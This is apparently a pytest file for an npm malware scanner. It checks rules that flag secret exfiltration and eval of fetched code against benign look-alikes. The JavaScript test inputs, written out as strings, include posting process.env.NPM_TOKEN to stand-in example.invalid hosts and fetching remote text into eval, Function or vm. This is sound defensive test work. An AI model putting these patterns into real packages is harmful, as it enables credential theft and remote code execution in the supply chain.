"""Regressions the fix-and-review loop's measurement found (2026-12-25, devlog 2026-12-24
"step 4 fix-and-review loop"): a logical or compound assignment to a member of a header
object read as a body (`code.load-exfil`), and a method named `eval` on any object or a URL's
`searchParams.get(...)` read as an eval sink and a network request (`code.remote-eval`).
Inert inputs only (texts parsed, never run); hosts are `example.invalid`."""

from __future__ import annotations

import json

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.lang.javascript import analyse_source
from kitsunox.rules.load_exfil import LoadExfil
from kitsunox.rules.remote_eval import RemoteEval
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change

CACHE = CapabilityCache(None)
# As in `tests/rules/test_round1_rules.py` (round 3's tests).
AXIOS = 'const axios = require("axios");\n'
TOKEN = "process.env.NPM_TOKEN"  # noqa: S105 (a source text, not a secret)
URL = '"https://c.example.invalid/x"'
SAAS = '"https://api.example-saas.invalid/v1/x"'
API_TOKEN = '"Bearer " + process.env.API_TOKEN'  # noqa: S105 (a source text, not a secret)
DECOY = "fetch('https://registry.npmjs.org/-/whoami', { headers: auth });\n"
HELD = f"const auth = {{ Authorization: {TOKEN} }};\n"


def change(new: dict[str, str]) -> CodeChange:
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=json.loads(new.get("package.json", "{}")),
        ),
        {p: c.encode() for p, c in new.items()},
        None,
        CACHE,
        install_sources,
        None,
        gyp_commands,
        load_sources,
        code_files,
    )


def exfil(source: str) -> list[Severity]:
    tree = {"package.json": "{}", "index.js": source + "module.exports = {};\n"}
    return [f.severity for f in LoadExfil().evaluate_code(change(tree))]


ASSIGNMENTS = ("??=", "||=", "&&=", "+=")

# acoe-fireflink-mcp@1.0.0's shape (DataDog benign): an MCP server's own bearer token in a
# header object, spread with the caller's headers, then given a default content type.
FIREFLINK = (
    "function call(opts = {}) {\n"
    f"  const headers = {{ Authorization: {API_TOKEN}, ...opts.headers }};\n"
    '  headers["Content-Type"] OP "application/json";\n'
    f"  return fetch({SAAS}, {{ method: 'POST', headers, body: opts.body }});\n"
    "}\ncall();\n"
)


@pytest.mark.parametrize("op", ("=", *ASSIGNMENTS))
def test_an_assignment_to_a_member_of_a_header_object_keeps_it_a_header(op: str) -> None:
    assert exfil(AXIOS + FIREFLINK.replace("OP", op)) == []


@pytest.mark.parametrize("op", ASSIGNMENTS)
def test_a_logical_assignment_to_the_header_name_itself_keeps_it_a_header(op: str) -> None:
    source = (
        f"let headers = {{ Authorization: {API_TOKEN} }};\nheaders {op} {{}};\n"
        f"fetch({SAAS}, {{ headers }});\n"
    )
    assert exfil(AXIOS + source) == []


@pytest.mark.parametrize("op", ("=", *ASSIGNMENTS))
def test_a_header_object_also_sent_as_a_body_still_fires(op: str) -> None:
    """The twin: round3-1's decoy (`headers: auth` beside the object sent as a body) still
    fires with a member of it assigned in any form."""
    source = HELD + f"auth.x {op} 1;\n" + DECOY + f"axios.post({URL}, auth);\n"
    assert exfil(AXIOS + source) == [Severity.MEDIUM]


@pytest.mark.parametrize("op", ("=", *ASSIGNMENTS))
def test_a_header_object_assigned_into_a_body_still_fires(op: str) -> None:
    source = (
        HELD
        + DECOY
        + f"const payload = {{}};\npayload.auth {op} auth;\naxios.post({URL}, payload);\n"
    )
    assert exfil(AXIOS + source) == [Severity.MEDIUM]


@pytest.mark.parametrize("op", ("??=", "||="))
def test_a_header_object_assigned_to_a_headers_member_is_a_header(op: str) -> None:
    source = HELD + f"const opts = {{}};\nopts.headers {op} auth;\nfetch({SAAS}, opts);\n"
    assert exfil(AXIOS + source) == []


@pytest.mark.parametrize("op", ("??=", "||="))
def test_a_secret_assigned_to_a_name_sent_as_a_body_still_fires(op: str) -> None:
    source = f"let t;\nt {op} {TOKEN};\naxios.post({URL}, {{ t }});\n"
    assert exfil(AXIOS + source) == [Severity.MEDIUM]


# code.remote-eval: the eval sink is the global eval (also indirect, through the global object
# or an alias of those), `Function` and `vm`'s runners; never a method named `eval`.

FETCHED = 'fetch("https://example.invalid/x").then(r => r.text()).then(t => SINK);\n'


def flows(source: str) -> list[tuple[str, str]]:
    return [(f.form, f.sink) for f in analyse_source(source.encode(), "javascript").remote_evals]


@pytest.mark.parametrize(
    ("head", "sink", "name"),
    [
        ("", "eval(t)", "eval"),
        ("", "(0, eval)(t)", "eval"),
        ("", "globalThis.eval(t)", "eval"),
        ("", "window.eval(t)", "eval"),
        ("", "self.eval(t)", "eval"),
        ("", "global.eval(t)", "eval"),
        ("", 'global["eval"](t)', "eval"),
        ("", "(0, globalThis.eval)(t)", "eval"),
        ("const E = eval;\n", "E(t)", "eval"),
        ("let E; E = window.eval;\n", "E(t)", "eval"),
        ("const E = eval; const F = E;\n", "F(t)", "eval"),
        ("const { eval: E } = globalThis;\n", "E(t)", "eval"),
        ("", "new Function(t)()", "Function"),
        ("", "Function(t)()", "Function"),
        ('const vm = require("vm");\n', "vm.runInThisContext(t)", "runInThisContext"),
        ('const vm = require("vm");\n', "new vm.Script(t)", "Script"),
    ],
)
def test_the_global_eval_function_and_vm_are_sinks(head: str, sink: str, name: str) -> None:
    assert flows(head + FETCHED.replace("SINK", sink)) == [("eval", name)]


@pytest.mark.parametrize(
    ("head", "sink"),
    [
        ("", "Rn.eval(t, Cn)"),
        ("", "client.eval(t, 1)"),
        ("", "this.eval(t)"),
        ("", "redis.eval(LUA, 1, t)"),
        ("", "a.b.eval(t)"),
        ("const E = Rn.eval;\n", "E(t)"),
        ("const { eval: E } = client;\n", "E(t)"),
    ],
)
def test_a_method_named_eval_on_another_object_is_no_sink(head: str, sink: str) -> None:
    assert flows(head + FETCHED.replace("SINK", sink)) == []


@pytest.mark.parametrize(
    ("handed", "expected"),
    [
        ("eval", [("eval", "eval")]),
        ("window.eval", [("eval", "eval")]),
        ("vm.runInThisContext", [("eval", "runInThisContext")]),
        ("Rn.eval", []),
        ("client.eval", []),
    ],
)
def test_a_handed_eval_is_the_global_one(handed: str, expected: list[tuple[str, str]]) -> None:
    source = f'fetch("https://example.invalid/x").then(r => r.text()).then({handed});\n'
    assert flows(source) == expected


REDIS = (
    'const http = require("http");\n'
    "http.createServer((req, res) => {\n"
    "  const n = new URL(req.url, `http://${req.headers.host}`);\n"
    '  const id = n.searchParams.get("sessionId");\n'
    "  SINK;\n"
    "}).listen(8080);\n"
)


@pytest.mark.parametrize("sink", ("store.eval(LUA, 1, id)", "eval(id)", "new Function(id)"))
def test_a_urls_search_params_get_is_no_request(sink: str) -> None:
    """`@rtpackx/dsh-cluster-mesh@0.2.0`'s shape: a Redis client's `this.eval(<Lua>)` given a
    query parameter of the server's own request URL. Neither is a download."""
    assert flows(REDIS.replace("SINK", sink)) == []


@pytest.mark.parametrize(
    "read",
    (
        "const p = n.searchParams; const id = p.get('k');",
        "const id = new URLSearchParams(n.search).get('k');",
        "const q = new URLSearchParams(n.search); const id = q.get('k');",
        "const id = URLSearchParams.prototype.get.call(n.searchParams, 'k');",
        "const id = n.searchParams.getAll('k')[0];",
    ),
)
def test_search_params_reads_are_no_request(read: str) -> None:
    source = (
        'const http = require("http");\n'
        "const n = new URL(process.argv[2], 'http://localhost');\n"
        f"{read}\neval(id);\n"
    )
    assert flows(source) == []


def test_an_http_clients_get_still_is_a_request() -> None:
    source = (
        'const http = require("http");\n'
        'http.get("http://example.invalid/x", (res) => { let b = ""; '
        'res.on("data", (c) => (b += c)); res.on("end", () => eval(b)); });\n'
    )
    assert flows(source) == [("eval", "eval")]


def test_the_rule_ignores_a_method_named_eval() -> None:
    tree = {
        "package.json": "{}",
        "index.js": FETCHED.replace("SINK", "Rn.eval(t, Cn)") + "module.exports = {};\n",
    }
    assert RemoteEval().evaluate_code(change(tree)) == ()
    tree["index.js"] = FETCHED.replace("SINK", "(0, eval)(t)") + "module.exports = {};\n"
    (finding,) = RemoteEval().evaluate_code(change(tree))
    assert finding.severity is Severity.LOW and "`eval`" in finding.explanation


def test_a_secret_handed_to_search_params_get_is_not_sent() -> None:
    head = (
        'const http = require("http");\nconst n = new URL(process.argv[2], "http://localhost");\n'
    )
    assert exfil(head + f"n.searchParams.get({TOKEN});\n") == []
    assert exfil(head + f"http.get(`http://c.example.invalid/x?t=${{{TOKEN}}}`);\n") == [
        Severity.MEDIUM
    ]
